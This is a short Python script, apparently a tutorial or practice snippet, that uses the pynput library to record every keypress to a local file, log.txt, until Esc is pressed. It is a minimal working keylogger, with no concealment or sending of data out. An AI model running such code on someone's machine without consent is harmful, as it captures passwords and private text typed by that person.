from pynput.keyboard import Key, Listener

def gravar(tecla):
    if tecla == Key.esc:
        return False
    open("log.txt", "a").write(str(tecla) + " ")

Listener(on_press=gravar).run()